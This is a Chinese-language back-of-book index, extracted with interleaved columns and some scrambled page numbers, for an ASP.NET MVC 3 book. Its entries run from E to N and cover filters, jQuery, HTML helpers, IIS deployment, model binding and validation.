404 结果，422

`editor-label` 类，549

特定 HTTP 结果状态码, 421–422

`EditorTemplates`，562, 564

验证，245–246

`EFDbContext` 类，174

视图，部署前检测，761–762

效果，视觉，在 jQuery 库中，699–701

`:even` 筛选器，686

`EFProductRepository` 类，176, 277

`ExampleController`，401

元素，替换，772–773

`Exception` 筛选器类型，429



# 索引

- `ellipsis` 按钮，778
- `exception` 筛选器，437–439、 441
- `Else` 操作方法，200
- `Exception` 属性
- `email`，发送，59–61
- `ActionExecutedContext` 类，445
- `email` 验证规则，jQuery 验证，637–639
- `ExceptionContext` 类，438
- `EmailAddress` 值，555, 557
- `EmailAddressAttribute` 类，639
- `ExceptionContext` 属性，438
- `EmailOrderProcessor`，239–241
- `ExpectedException` 特性，146
- `EmailSettings` 类，240–241
- `ExceptionHandled` 属性
- `EmailSettings.WriteAsFile` 属性，240
- `empty()` 方法，697
- `exceptions`，导致 Visual Studio 调试器中断
- 筛选，产品列表，195–198
- 开启，315–317
- 筛选扩展方法，97–99
- `ExceptionType` 参数，146
- 筛选器，387、 427–459
- `ExceptionType` 属性，`HandleErrorAttribute` 类
- 操作和结果，442–448
- 440
- 用于创建筛选器的内置类，447–448
- `Execute()` 方法，386–388、 394, 501
- `OnActionExecuted` 方法，443–445
- `ExecuteResult` 方法，396, 400、 424–425
- `OnActionExecuting` 方法，442–443
- `ExpectedException` 特性，83
- 结果筛选器，445–446
- `Expiration` 属性，734
- 高级功能，448–454
- `Expired` 属性，734
- 无特性筛选，448–449
- 显式模型验证，604–606
- 全局筛选器，450
- Express 版本，Visual Studio 2010，18
- 排序筛选器执行，451–454
- 可扩展性，ASP.NET MVC，10
- 使用其应用授权，281–282
- 可扩展标记语言 (XML) 数据，返回
- 单独应用于操作方法，430
- 416
- 应用于控制器和操作方法，430–431
- 扩展方法，94–99
- 应用于接口，95–97
- 授权，431–437
- 筛选，97–99
- 身份验证筛选器，432–434



外部 HTML 辅助器，514–516

内置的，435–437

内置的，454–459

`OutputCache` 筛选器，455–459

■ **F**

`RequireHttps` 筛选器, 455

异常，437–439, 441

工厂，控制器

四种基本类型，429

内置的，464–468

jQuery，686–688

自定义的，462–464

内容筛选器, 687

概述，461–462

表单筛选器, 688

`fadeIn()` 方法，701

参数，149–150

`fadeOut()` 方法，701

`FindPartialView` 方法，494, 497

`fadeTo()` 方法，701

`FindView` 方法，494, 497–499

`fadeToggle` 方法，700–701

完成按钮，292, 790

`Fail()` 方法, 145

完成方法，488

`Fail(string)` 方法，145

Firebug，679–681, 714

`FakeMembersRepository` 类，81

Firebug 按钮，Firefox，679

`FakeRepository` 类，139, 143–144, 148

Firebug Lite，681

特性，实现，147

Firefox 浏览器，87, 679–681, 714

Fiddler，713–714

第一类，453

文件菜单, 290, 780

第一个控制器，464

`File` 方法，418, 420

第一个扩展方法，106

文件扩展名，382

`:first` 筛选器, 686

`FileContentResult` 类，295, 418

`:first-child` 筛选器, 687

`FileContentResult.FileContents` 属性，421

`FirstController` 类，462–463, 467

`fileDownloadName` 参数，419

`FirstName` 属性，545, 581, 583

`FileDownloadName` 属性，420–421

`FirstOrDefault` 扩展方法，106

`FileLocation` 属性，240

Flash 应用程序，477

`filename` 参数，419

流畅 API，692

`FileName` 属性，421

页脚部分，535

`FilePathResult`，418, 421

`footerStyle` 参数，`GetHtml` 方法，526



# 索引

- `FileResult`类，296, 398, 418, 420–421
- `foreach`循环，96, 185, 563, 659–660
- 文件
  - 伪造输入，711–713, 715
  - 复制，通过其部署应用程序，784–785
  - 忘记密码功能，725
  - 返回，418–420
  - 表单元素，49, 653–654
  - 直接从磁盘发送，420
  - 表单过滤器，688
  - 使用模型绑定接收上传，591–592
  - 表单输入元素，717
- `FileStreamResult`类，418, 421
- `<FORM>`标签，713
- `fillEmptyRows`参数，`GetHtml`方法，526
- `Format`参数，`Column`方法，527
- `FilterByCategory`方法，98–99
- `FormattedModelValue`属性，568
- `FormCollection`类，590
- `GetValidators`方法，622
- 表单
  - `GetValue`方法，593, 597
  - 使用内置 HTML 辅助方法创建，516–517
  - `GetValueProvider`方法，593
  - 用于新年晚会派对应用示例
    - `GetVaryByCustomString()`方法，`Global.asax.cs`
    - 创建，47–50
    - 文件，456
    - 模型绑定，52
    - `GetVirtualPath()`方法，368, 372
    - 渲染视图，52–54
    - `.git`文件夹，784
    - 验证，54–58
    - 全局程序集缓存（GAC），764
    - 非侵入式 Ajax，651–653
  - 全局过滤器，450
  - `Forms`身份验证，734–738
    - 全局命名空间优先级，465–466
    - 和 ASP.NET 平台，无 Cookie，738
    - `Global.asax`
      - 无 Cookie，738
      - 添加路由条目，476
      - 设置，735–738
      - `Application_Start`方法，497, 505
    - `Forms`身份验证功能，280–281
    - `GlobalFilterCollection`参数，450
    - `FormsAuthentication.Authenticate`方法，287
    - Google Chrome，714
    - `FormsAuthentication.Decrypt`方法，734
    - Google Web Accelerator，382
    - `FormsAuthentication.SetAuthCookie()`方法，737
    - 优雅降级，654–656, 661–662
    - `FormsAuthenticationTicket`对象，734
    - 图形用户界面（GUI）平台，68
    - `FormsAuthProvider`类，283, 748
    - `Greeting`属性，42
    - `FormValueProvider`类，590



`grids`，产品，252–253

`Func` 参数, 180

`GridView` 控件，187

函数，包括代码块中的多个函数，119–120

`:gt(n)` 过滤器，686

`GuestResponse` 类，44, 46, 48, 52–54, 57–58

`GuestResponse` 选项，46

### **G**

`GuestResponse` 参数，52

`GuestResponse` 属性，54

`GAC`（全局程序集缓存），764

`GuestResponse` 类型，52

泛型参数，[具有]的方法，470

`GuestResponse.cs` 文件, 44

泛型模板，用于模型模板，565–566

`GUI`（图形用户界面）平台，68

`get` 代码块，90

`Get` 方法，129, 382

`GET` 请求，277, 351, 382–383, 455, 477, 519, 644,

### **H**

667, 712

`GetCart` 方法，223

`HandleErrorAttribute` 类，430, 439

`GetClientValidationRules` 方法，`IClientValidatable`

`HandleErrorAttribute` 过滤器，440–441

接口，639

`HandleErrorAttribute` 属性，440

`GetControllerInstance` 方法，137, 468

`HandleErrorInfo` 视图模型对象，441

`GetControllerSessionBehavior` 方法，464, 478–479

`HandleNonHttpsRequest` 方法, 455

`GetControllerType` 方法，`DefaultControllerFactory`

`HandleUnauthorizedRequest` 方法，

类，468

`AuthorizeAttribute` 类，435, 437

`GetConverter` 方法，559

`HandleUnknownAction` 方法，`Controller` 类，475

`GetFullHtmlFieldName()` 方法，568

`hasClass('myClass')` 方法，693

`GetFullHtmlFieldId()` 方法，568–569

`:has('selector')` 过滤器，687

`GetFullHtmlFieldName` 方法，569

`:header` 过滤器，686–687

`GetHtml` 方法, 525–527

`Header` 参数，`Column` 方法，527

`GetHttpMethodOverride` 方法，478

`headerStyle` 参数，`GetHtml` 方法，526

`GetImage` 方法，293–297

`Height` 列, 695

`GetLegacyURL` 操作方法，369

`Height` 标题，694

`GetLegacyURL.cshtml`，369

`Height` 属性，`Summit` 类，674

`GetProducts` 接口，151

`heightFt` 类，700

`GetProducts` 方法，149

辅助方法，HTML，179–182



`GetPropertyValue()` 方法，756

`.hg` 文件夹，784

`GetRemoteData` 方法，482

隐藏字段 HTML 元素，HTML 帮助器，518, 520

`GetRolesForUser` 方法，752

`HiddenInput` 特性，264, 291, 50, 55, 2–5, 53, 559

`GetRouteData()` 方法，368, 371

`HiddenInput` 属性，552

`GetUsefulData` 方法，507, 509, 511

`HiddenInput` 值，557

`GetValidation` 方法，622

`hide` 方法，701, 707

# 索引

`HideSurroundingHtml`，571

`Html.HttpMethodOverride` 帮助器方法，477

高亮显示，当前类别，207–209

`Html.LabelForModel` 帮助器，553

劫持，722–723

`Html.Partial` 方法，193

历史，MVC 模式，63

`Html.RenderPartial` 帮助器方法，193

整体开发平台，14

`Html.RouteLink` 方法，367

`Home` 控制器类，51, 53, 334–335, 337, 339, 359, 380, 464, 503

`Html.Row` 帮助器，717

`Html.TextBox` 帮助器，568, 585

`HomeAddress` 属性，559–560, 569, 581, 597

`Html.TextBoxFor` 方法，179, 232, 543, 636

`HomeAddress.Line1`，581

`Html.TextBoxFor(x => x.Name)`，57

`HomeAddress.PostalCode`，569

`Html.ValidationMessageFor` 帮助器方法，610

`HomeController` 类，34–35, 45, 51, 319, 340, 347, 377, 380, 577

`Html.ValidationSummary` 方法，56, 288, 632

HTTP（超文本传输协议）

`HomeController` 方法，53

约定，在 URL 生成中遵循，382–383

`HomeController.cs` 文件，35, 38

主页视图，399

工作原理，712–713

`Home/RsvpForm` URL，45, 51

方法，350–352, 475, 477–478

托管服务，使用，23

请求，472, 713



### 索引条目

`hostnames`，将网站绑定到，780–781

`requests`，伪造的, 713–715

`href` 属性, 360

返回错误和代码，421–423

`HTML`（超文本标记语言）

401 结果，422–423

属性, 364, 634

404 结果, 422

添加到, 521

特定 HTTP 结果代码, 421–422

验证, 636–638

通过 MVC 进行严格控制, 11

绕过字符串编码, 510

`HTTP` 头部, 712

编码，Razor 引擎，716–717

`HttpContent.Profile` 属性, 754

表单，MVC 框架，477–478

`HttpContext` 属性，`ControllerContext` 类，433

辅助方法，179–182

`HttpContext.Application` 属性，390](#index_split_005.html#p386)

辅助程序，512–531, 684

`HttpContextBase` 类, 331, 361, 433

向[视图]添加动态内容, 507](#index_split_007.html#p501)

`HttpContext.Cache` 属性，390

内置的，516–519, 530–531

`HttpContext.Items` 属性，390

外部的，514–516

`HttpContext.Session` 对象，480](#index_split_007.html#p475)

内联的，513–514

`HttpContext.Session` 属性, 390, 480

注入，XSS 与，715–722

`HttpContext.User.Identity.Name`，726](#index_split_011.html#p716)

通过渲染视图返回, 399–403

`HttpGet` 属性, 52

字符串编码，Razor 引擎, 509–511

`HttpMethod` 属性, 478, 652

通过 MVC 进行严格控制, 11

`HttpMethodConstraint` 类，351](#index_split_004.html#p348)

`HTML Agility Pack`，717](#index_split_011.html#p707)

`HttpOnly` cookie，723](#index_split_011.html#p713)

`HTML` 元素，502, 518

`HttpOnly` 标志, 723

`HTML` 过滤，717

`HttpPost` 属性，52, 242, 472, 517

`Html` 值, 557

`HttpPost` 选择器，472](#index_split_006.html#p467)

`Html.Action` 辅助方法，457

`HttpPostedFileBase` 类型，591](#index_split_008.html#p584)

`Html.ActionLink` 方法，45, 359, 363, 365

`HttpRequestBase` 类, 331, 396, 670

`Html.AntiForgeryToken()` 方法，725–726

`HttpResponseBase` 类，331, 394



# 索引

`htmlAttributes`参数，`GetHtml`方法，526

`HTTPS`连接，791

`Html.BeginForm()`方法，49，51，179，218，275，293

`https://`协议前缀，455

592，651

`HttpStatusCodeResult`类，423

`Html.CheckBoxFor`，543

`HttpUnauthorizedResult`类，40，398，434，737

`Html.DisplayFor`辅助器，545

超文本标记语言。*参见* HTML

`Html.DropDownListFor`辅助器，561

超文本传输协议。*参见* HTTP

`Html.EditorFor`辅助器，544，550，552，560，634

连字符（`-`），HTML 属性名称，638

`Html.EditorFor(m => m.SomeProperty, "MyTemplate")`，564

`Html.EditorForModel`方法，238，272，550–551

■ **I**

563–564，574

`HtmlFieldPrefix`属性，568–569

`(?i)`修饰符，`RegularExpression`属性，617

`HtmlHelper`对象，515

`IActionFilter`接口，430，442–443，448

`Html.HiddenFor`，229

`IActionInvoker`接口，468–469，494

■ 索引

`IAsyncController`接口，483

扩展数据库，290

`IAsyncResult`实现，489

实现`GetImage`操作方法，294–297

`IAsyncResult`参数，490

将图像保存到数据库，293–294

`IAuthorizationFilter`接口，431，435，448

更新实体框架概念模型，

`IAuthProvider`接口，288

291–292

`ICalculator`接口，502–503

上传 UI 元素，292–293

`IClientValidatable`接口，638，640

`IMembersRepository`接口，76–77，80

`IController`类，使用其创建控制器，385–387

`IModelBinder`接口，578

`IController`接口，387，393，465，468，470

`IModelBinder.BindModel`方法，578

`IControllerActivator`接口，466–467

`IModelBinderProvider`接口，599

`IControllerFactory`接口，462，464，478–479

实现，注册，241

`id`属性，48，364，657，684

导入应用程序链接，IIS 管理器工具，786

`id`参数，342，649

导入应用程序包向导，787–790

`Identity Column`属性，171

从`Web.config`导入按钮，777

`IDependencyResolver`接口，321

入站 URL 匹配，368

`IDependencyResolver.GetService`方法，466–467

包含包/发布中配置的所有数据库

IDE（集成开发环境），17。*另请参见*

SQL 选项卡选项，776

*另请参见* Microsoft Visual Studio IDE

`Include`属性，583

`IDictionary<string, Person>`，588

入站 URL，325

`IDiscountHelper`接口，131

`Inconclusive()`方法，145

`IDisposable`接口，464，517

`Inconclusive(string)`方法，145

`IEmailSender`接口，74–77

`Increment`方法，486

`IEnumerable`序列，522

`Index`操作，220–221，255，282，327，335，337，378

`IEnumerable<Product>`接口，95–96，98，148，166

380，715

178

索引元素，587

`IEnumerable<SportsStore.Domain.Entities.Product>`，

`Index`方法，36，38，113，201，315，319，457，470，649

166

661

`IEnumerable<string>`，205

`Index`字符串，122

`IEnumerable<T>`接口，97，105，107，110

`Index`视图，123，256，503，649

`IEnumerable<string>`视图模型，537

`Index.cshtml`文件，39–40，114，258

`IEnumerable<CartLine>`，214

`Index.cshtml`视图，44，319，458，648，658，673

`IExceptionFilter`接口，438–439，448

索引，具有非连续元素的集合，587



`if` `blocks, 119,` `678`

`Infrastructure folder, 282,` `370`

`IIS` (Internet Information Server), `23, 26–` `30` `,` `779–78` `1`

`inherits` 标签, `503`

`应用程序池, 780`

初始化器，对象和集合，`92–9` `3`

`虚拟目录`, `779–7` `80`

`Inject` 属性`e, 502`

`网站`, `779–78` `1`

`内联代码`, `506–5` `12`

`IIS` (Web 服务器) 框，添加角色向导，`24`

`@using` 标签, `508`

`IIS` (Web 服务器) 角色设置，服务器管理器工具，

向 `视图, 506` 添加动态内容

`733`

动态类型视图，`511–512`

`IIS 身份验证` `功能, 732`

命名空间

`IIS 身份验证` 模式，`732`

添加到 `Web.config`, `508–5` `09`

`IIS` 基础知识，`779–` `781`

导入到视图，`507–5` `08`

将网站绑定到主机名、IP 地址，

`Razor` HTML 字符串编码，`509–51` `1`

和端口，`780–` `781`

`内联 HTML` 帮助器，`513–` `514`

网站和虚拟目录，`780`

`InnerHtml` 属性，`TagBuilder` 类，`515`

`IIS Express`, `22`

输入，接收，`389–` `393`

`IIS` 功能组，`身份验证图标, 732`

`使用操作方法参数, 391–393`

`IIS 管理器工具, 737, 744` `–74` `5, 76` `3, 781` `,` `785–` `786`

来自上下文对象，`389–391`

`IIS 管理器窗口, 747`

输入`控件, 48` `, 713`

`IIS .NET 用户` 工具，`744–7` `47,` `751`

输入元素，`48, 52` `,` `237,` `551–5` `52,` `587,` `597,` `661,`

`IList<string>`, `585`

`685`

`ImageData` 属性，`291–` `292`

`:input` 筛选器，`688`

`ImageMimeType` 属性，`291–` `292`

输入帮助器，`517–51` `9, 521`

图像，上传，`290–2` `99`

输入/输出完成`端口 (IOCP), 484, 49` `0`

`显示产品图像, 298–` `299`

`input-validation-error` 类，`58` `, 605`



# 索引

增强领域模型，290–291

input-validation-error 样式，606

---

## I

`Insert` 方法，594

`IProductsRepository` 接口，163

`Insert` 转换，767–768

`ipSecurity` 元素，759

`insertAfter` 方法，696–697

`IQueryable<T>` 接口，110, 163

`InsertAfter` 转换，767, 769

`IResultFilter` 接口，430, 445, 448

`insertBefore()` 方法，697

`Is<T>()` 方法，150

`InsertBefore` 转换，767, 769

`IsAdmin` Cookie，713

`InsertionMode` 属性，`AjaxOptions` 类，652

`IsAjaxRequest` 方法，670

`安装` 按钮，21, 24, 128

`IsAny<T>()` 方法，150

安装

- .NET Framework 4 版本，25–26
- 必备软件，19–21
- 可选组件，21–22
- Visual Studio 2010，17–19
- Web 部署工具 2.0，25–26

`instance-from-a-pool` 选项，对象生命周期管理，78

`instance-per-HTTP-request` 选项，对象生命周期管理，78

`instance-per-thread` 选项，对象生命周期管理，78

`int` 参数，578

`int` 属性，729

集成开发环境 (IDE)，17。*另请参阅* Microsoft Visual Studio IDE

集成测试，78, 87–88

交互，382

接口

- 将扩展方法应用于，95–97
- 定义，238
- 实现，238–240

`IsApproved` 属性，545, 549, 569, 583

`IsChildAction` 属性，`ControllerContext` 类，433

`IsFalse(bool, string)` 方法，145

`IsFalse(bool)` 方法，145

`IsInRange<T>` 方法，150

`IsInstanceOfType(object, Type)` 方法，145

`IsInstanceOfType(object, Type, string)` 方法，145

`IsLocal` 属性，`HttpRequestBase` 类，436

`IsNotInstanceOfType(object, Type)` 方法，145

`IsNotInstanceOfType(object, Type, string)` 方法，145

`IsNotNull(object, string)` 方法，145

`IsNotNull(object)` 方法，145

`IsNull(object, string)` 方法，145

`IsNull(object)` 方法，145

`IsPersistent` 属性，734

`IsRegex` 方法，150

`IsSectionDefined` 帮助器，535

`IsSpecialName` 标志，470

`IssueDate` 属性，734

`IsTrue(bool, string)` 方法，145

`IsTrue(bool)` 方法，145



`Internet Application`控制器, 308

`IsValid`方法, 618, 620, 638, 640

`Internet Application`选项, 32

`IsValidForRequest`方法,

`Internet Application`模板, Visual Studio, 79

`ActionMethodSelectorAttribute`类, 473–

Internet Explorer, 87, 714

474

`Internet Explorer`8, 714

`Item`类, 81, 84

`Internet Explorer`9, 679

`IterativeValueCalculator`类, 135–136

`Internet Information Server`. *参见* `IIS`

`IValidatableObject`接口, 621–622

`Internet Protocol`地址. *参见* `IP`地址

`IValueCalculator`类, 126–127, 129–131, 133, 136

`Intranet Application`控制器, 308

`IValueCalculator`实现, 131

`Intranet Application`项目模板, 731

`IValueCalculator`接口, 126, 129, 135–136

`InvalidOperationException`类, 86, 590

`IValueProvider`接口, 589–590, 592

`InvariantCulture`, 593

`IView`类, 495–496

`Inversion of Control` (`IoC`), 75

`IView`实现, 496–497

`InvokeAction`方法, 468, 475

`IView`接口, 494–496

`IoC` (`Inversion of Control`), 75

`IViewEngine`实现, 496–497

`IOCP` (`Input/Output Completion Ports`), 484, 490

`IViewEngine`接口, 493, 495, 497, 504

`IOrderProcessor`接口, 238, 241, 243

`IView.Render`方法, 502

`IP` (`Internet Protocol`) 地址

绑定网站到, 780–781

客户端, 检查, 723

使用限制访问, 758–760

`ip`地址, 绑定网站到, 780–781

`IPriceReducer`类, 139–140

### **J**

`IProductRepository`接口, 138–140, 148, 151, 163,

168, 176, 276

`Java`服务器, 87

`IProductRepository`参数, 164

`JavaScript`命令行, 679

`IProductRepository.GetProducts`方法, 148

`JavaScript`控制台, `Chrome`, 681

# 索引



### JavaScript 控制台选项，Chrome，681

检测 Ajax 请求的实际操作 方法，669–

JavaScript 调试器，676

670

JavaScript 语言，字符串编码与 XSS，720–

在浏览器中处理，668–669

722

接收数据，670

## JavaScript 库

`Json` 辅助程序，531

精简版本，628

`Json` 方法，644, 666–667

客户端验证所需，627

`json2.js` 库，671

使用 CDN ，629

`JsonData` 方法，666

JavaScript 对象表示法格式。*参见* JSON 格式

`JsonRequestBehavior` 枚举，667

`JavaScriptResult` 类，398

`JsonRequestBehavior.AllowGet` 值，644, 667

`JavaScriptStringEncode` 方法，Ajax 辅助类，

`JsonResult` 类，398

721

`JsonResult` 类型，643

`jQuery()` 函数，682–698

`JSON.stringify` 函数，671

## jQuery 文件

包含在 Visual Studio MVC 框架项目中，676

**K**

顺序，628

`jQuery in Action` 书籍，673

Katz, Yehuda，673

jQuery IntelliSense，678–679

`Keep` 方法，413

jQuery 库，673–708

基本理论，682–688

DOM，689–690, 694–698

**L**

过滤器，686–688

方法，688–690, 693

`Label` 方法，546

选择器，683–686

`LabelFor` 方法，546

事件，698–699

`LabelForModel` 方法，547

示例项目，673–675

标签，用于模型元数据，553–554

引用，675–677

Lambda 表达式，99–101, 489

UI，701–708

## 语言特性

制作更好的按钮，703–704

### C#

引用，702

匿名类型，102

滑块，704–708

自动类型推断，101

视觉效果，699–701

自动实现的属性，89–92

编写代码，678–679, 682

扩展方法，94–99

jQuery UI 书籍，701

Lambda 表达式，99–101



`jQuery Validation` 库，626， 635

`LINQ`，103–110

`jQuery` 验证规则，637

对象和集合初始化器，92–93

`jQuery` 版本，管理，677

`Razor` 视图引擎语法，110–124

`jQuery` 网站，30

基本视图，114–124

`jquery-1.5.1.js` 文件，676

示例项目，110–114

`jquery-1.5.1.min.js` 文件，651, 676

语言集成查询（`LINQ`），86， 103–108， 110

`jquery-1.5.1-vsdoc.js` 文件，676, 678

最后一个类别，453

`jQuery('a').hide()` 语句，681

最后一个扩展方法，106

`jquery-ui.js` 文件，676

`:last` 筛选器，686

`jquery-ui.min.js` 文件，676

`:last-child` 筛选器，688

`jquery.unobtrusive-ajax.js` 文件，651

`LastName` 属性，545

`jquery-unobtrusive-ajax.js` 文件，676

`LastOrDefault` 扩展方法，106

`jquery.unobtrusive-ajax.js` 库，653

`Layout.cshtml` 文件，122–123， 189–190， 222， 662， 677，

`jquery-unobtrusive-ajax.min.js` 文件，676

704

`jquery-validate.js` 文件，676

布局

`jquery-validate.min.js` 文件，676

创建以用于应用程序管理

`jQuery.validate.unobtrusive.js` 文件，641

视图，253–255

`jquery-validate-vsdoc.js` 文件，676

在其中定义公共内容，189–190

`jQuery` 包装集，682

MVC 约定，310

`JSON`（`JavaScript Object Notation`）格式，665–672

概述，122–123

向控制器添加支持，666–667

不使用布局工作，123–124

数据，返回，417

泄漏抽象，6

■ 索引

旧版 ASPX 引擎，493

`MakeBooking.cshtml` 视图，602–603， 630

`LegacyController`，368

`MakingBooking` 视图，630

`LegacyRoute`，370

管理主页，IIS 管理器工具，28

`legacyURL` 属性，371–372

管理服务委派图标，IIS 管理器

长度验证规则，jQuery Validation，637

工具，27

对 HTML 的有限控制，6

管理服务图标，IIS 管理器工具，28




`LimitShoppingCart` 类，第 134、136 页

管理服务选项，添加角色向导，第 24 页

`line.Product.ProductID`，第 229 页

管理服务角色服务，第 24 页

链接到绝对 URL 的情况，HTML 辅助方法，第 523 页

`map` 方法，第 707 页

链接到任意路由数据的情况，HTML 辅助方法，第 524 页

`MapRoute` 方法，第 330、338、349、367、376–377 页

链接到命名操作/控制器的情况，HTML 辅助方法，

在目标位置标记为 IIS 应用程序选项，

第 523 页

发布 Web 对话框，第 792 页

链接到命名路由的情况，HTML 辅助方法，第 524 页

`Master` 属性，`HandleErrorAttribute` 类，第 440 页

链接，第 523–524 页

`MasterLocationFormats` 属性，第 504 页

指向操作，第 380–381 页

`Match` 方法，第 353 页

使用 Ajax，第 658–662 页

匹配模式，定位器属性模式，第 774–776 页

其中的完全限定 URL，第 365 页

`Max Min` 扩展方法，第 106 页

页面，显示，第 178–187 页

`MaxValue` 常量，`Range` 属性，第 617 页

LINQ（语言集成查询），第 86、103–108、110 页

`.mdf` 文件，第 741 页

LINQ 查询，第 530 页

`MemberName` 属性，`ModelValidationResult`

`LinqValueCalculator` 类，第 126–127、129–132 页

对象，第 625 页

`List` 方法，第 165、176、178、184、195–196、201 页

`Membership` 类，第 748 页

`Membership` 提供程序，第 740–749 页

`Product` 对象的 `List`，第 165 页

列表视图，第 185、255–259 页

以及 ASP.NET 平台，设置，第 740 页

`List.cshtml` 视图，第 188–189、191、193、200、309 页

自定义，第 747–749 页

产品列表，显示，第 164–168 页

管理，第 743–747 页

字面 URL，重定向到，第 409–410 页

使用 IIS.NET 用户工具，第 744–747 页

`LoadingElementDuration` 属性，`AjaxOptions`

使用 WAT，第 743 页

类，第 652 页

手动准备 SQL Server，第 741–742 页

`LoadingElementId` 属性，第 652、657 页

`SqlMembershipProvider` 类，第 740–741 页




本地选择器，474

`MembershipProvider` 类，747

`Locals` 窗口，315

`MembersRepository` 类，76

`location` 元素，759

`Menu` 操作方法，201, 203–205, 207–208

`Location` 参数，456

`Menu.cshtml`，208

位置，视图搜索，503–505

`MergeAttribute(string, string, bool)` 方法，

`Locator` 特性，773–776

`TagBuilder` 类，517

登录尝试，处理，737–738

`Message` 参数，451

`loginUrl` 特性，280, 736

`Message Received`，150

`LogOn` 操作，356

`META HTTP-EQUIV="refresh"` 命令，725

`LogOn` 方法，284, 288

元数据

`LogOnViewModel`，284–285

提供程序系统，570–576

松散耦合的组件，以及依赖

创建自定义，571–574

注入，74–78

自定义数据注解，574–576

容器，77–78

使用其指定验证规则，616–620

示例，76–77

自定义属性验证特性，618–619

概述，74–76

模型验证特性，619–620

`Low testability`，6

`Metadata.Model` 属性，625

`:lt(n)` 筛选器，686

`Metadata.PropertyName` 值，624

`MetadataType` 特性，559

`method selector`，149

■ **M**

`MethodInfo` 对象，`IsValidForRequest` 方法，473

方法

计算机密钥，734–735

CSS，690–693

`Main` 方法，129

jQuery，688

`Make Booking` 按钮，632

Microsoft Developer Network (MSDN)，30

`MakeBooking` 方法，603, 630

Microsoft Visual Studio，303–310

`MakeBooking` 视图，606, 610

Internet 和 Intranet 应用程序控制器，308

■ 索引

MVC 约定，309–310

创建自定义，571–574

自定义数据注解，574–576

针对 Controller 类，309

针对布局，310

模板化视图帮助器

针对视图，309–310

以及复杂类型参数，559–560

Microsoft Visual Studio IDE

自定义显示模板，565



# 解决方案与项目，156–158

自定义编辑器模板，561–564

单元测试，138–147

通用模板，565–566

实现功能，147

向模板传递额外元数据，

项目，139–141

569–570

单元测试，141–146

替换内置模板，566–567

Microsoft Windows，身份验证，731–733

从模板样式化生成的 HTML，548–549

`MicrosoftAjax.js`，654

使用模型元数据，550–559

`MicrosoftMvcAjax.js`，654

使用`ViewData.TemplateInfo`属性，568–

`Microsoft.Web.Helpers`程序集，531

569

MIME 类型，382

模型验证，271–272, 601–645

最小化文件，jQuery，676

替代技术，612–625

`MinValue`常量，`Range`属性，617

自定义验证提供程序，622–625

混合模式身份验证选项，WebPI，25

自验证模型，621–622

模拟仓库，163–164

使用元数据指定验证规则，

模拟工具，81

616–620

`Mock.Object`属性，151

模型绑定器中的验证，612–616

模拟，148–151

属性，619–620

方法选择器，149

客户端，626–642

参数过滤器，149–150

自定义，635–642

返回结果，150–151

启用和禁用，627–629

模型绑定功能，69, 389, 577–599

显示验证消息，606–611

避免允许更改敏感属性，

示例项目，601–603

729–730

显式，604–606

自定义，592–599

远程，642–645

依赖感知模型绑定器，594–595

`modelAccessor`参数，573

模型绑定器提供程序，598

`ModelBinder`属性，599

`ModelBinder`属性，599

`ModelBinder`类，623



`value providers`（值提供程序），592–594

`ModelBinders.Binders.Add` 方法，598

与默认绑定器类一起使用，578–588

`ModelBindingContext` 类，578

集合，585–587

`ModelClientValidationRule` 对象，639

复杂类型，581–584

模型级错误，608

字典，587–588

`ModelMetadata` 类，622–624

简单类型，580

`ModelMetadata` 对象，573, 575

用于表单，52

`ModelMetadataProviders.Current` 属性，574

手动调用，588–591

`Model.PropertyName`，54

处理绑定错误，590–591

模型

将绑定限制到特定数据源，

属性，支持客户端验证，

589–590

638–640

用于接收文件上传，591–592

绑定，223–224, 228

验证，612–616

定义，111

`Model` 类，191

领域

模型元数据，与模板化视图助手一起使用，550–559

增强，290–291

扩展，233

应用于伙伴类，558–559

Entity Framework 概念模型，更新，291–292

控制可见性，550–553

用于新年晚会应用示例，43–44

用于数据值，554–556

自验证，621–622

用于标签，553–554

验证，271–272

选择显示模板，556–558

`Models` 文件夹，65, 111, 182, 284, 306, 375

模型对象，115, 404–405

`ModelState` 属性，243, 288, 590, 604

`Model` 属性，596

`ModelState.AddModelError` 方法，243, 604, 609

模型模板，543–576

`ModelState.IsValid` 属性，55, 243, 591, 605, 616

元数据提供程序系统，570–576

`ModelState.IsValidField` 方法，604, 609

■ 索引

`modelType` 参数，573



依赖注入示例，76–77

`ModelType` 属性，`ModelMetadata` 类，623

依赖注入与，74–76

`ModelValidationProvider` 类，622

对比模型-视图模式，67

`ModelValidationResult` 类，624

对比智能 UI 模式，66–67

`ModelValidator` 对象，622

使用 TDD，78–81, 87

`ModelValidatorProviders.Providers.Add` 方法，625

对比三层模式，67–68

模型-视图-控制器架构。*参见* MVC

单元测试，78–87

架构

变体，68–69

模型-视图-控制器框架。*参见* MVC

MVC 3 项目，303

框架

MVC 客户端验证，635

模型-视图-控制器模式。*参见* MVC 模式

MVC 异常处理策略，451

模型-视图-展示器（MVP）模式，68

MVC 源代码，531

模型-视图-视图模型（MVVM）模式，69

`MvcBuildViews` 选项，761

`MonoRail`，对比 ASP.NET MVC，14

`MvcForm` 类，517

`Moq` 框架，148–153

`MvcHtmlString` 类，506, 510, 515, 717

添加到项目，148

`MvcRouteHandler` 类，330, 371

模拟对象，148–151

MVP（模型-视图-展示器）模式，68

方法选择器，149

MVVM（模型-视图-视图模型）模式，69

参数过滤器，149–150

`MyAction` 方法，471

返回结果，150–151

`MyApp.csproj` 文件，761

使用其进行单元测试，151–153

`MyEmailSender` 类，75, 77

使用其进行验证，153

`MyPriceReducer` 类，140–141, 144

MSDN（微软开发者网络），30

`MyPriceReducer.ReducePrices` 方法，141

`MultilineText` 值，555–557

`MyPriceReducerTest.cs`，143

`multipart/form-data`，293, 592

`MyProject` 命名空间，466

多个过滤器，在 `Controller` 类中应用，431

`myserver.mydomain.com`，365

多选 HTML 元素，HTML 帮助器，522

`MyStronglyTypedPartial` 类，537

`MultiSelectList` 参数，522

`MyUtility` 类，507

`MustBeTrue` 特性，620, 642

`MyView.cshtml`，388

`MustBeTrueAttribute` 特性，618

`MustBeTrueAttribute` 类，641

MVC（模型-视图-控制器）架构，69

■ **N**



# 索引

## A

- `history` 和 `benefits`，63
- `variations`、`MVP`，68
- `name` 属性，48、582–583、735、776
- `MVC`（模型-视图-控制器）约定，309–310
- `Name` 参数，553
- `MVC`（模型-视图-控制器）框架，728–730
- `Name` 属性，54、58、90–91、102、527、674、734
- `application logic`，507
- `namespaces`
  - 避免允许模型绑定更改
  - 添加到 `Web.config`，508–509
  - 敏感属性，729–730
  - 导入到视图中，507–508
  - 避免意外暴露操作方法
  - 优先级排序，465–466、728–729
  - 按优先级排序控制器，346–349
- `HTML forms`，在其中覆盖 HTTP 方法，477–478
- `naming convention`，在 C# 中，429
- `NavController` 类，201、204–205
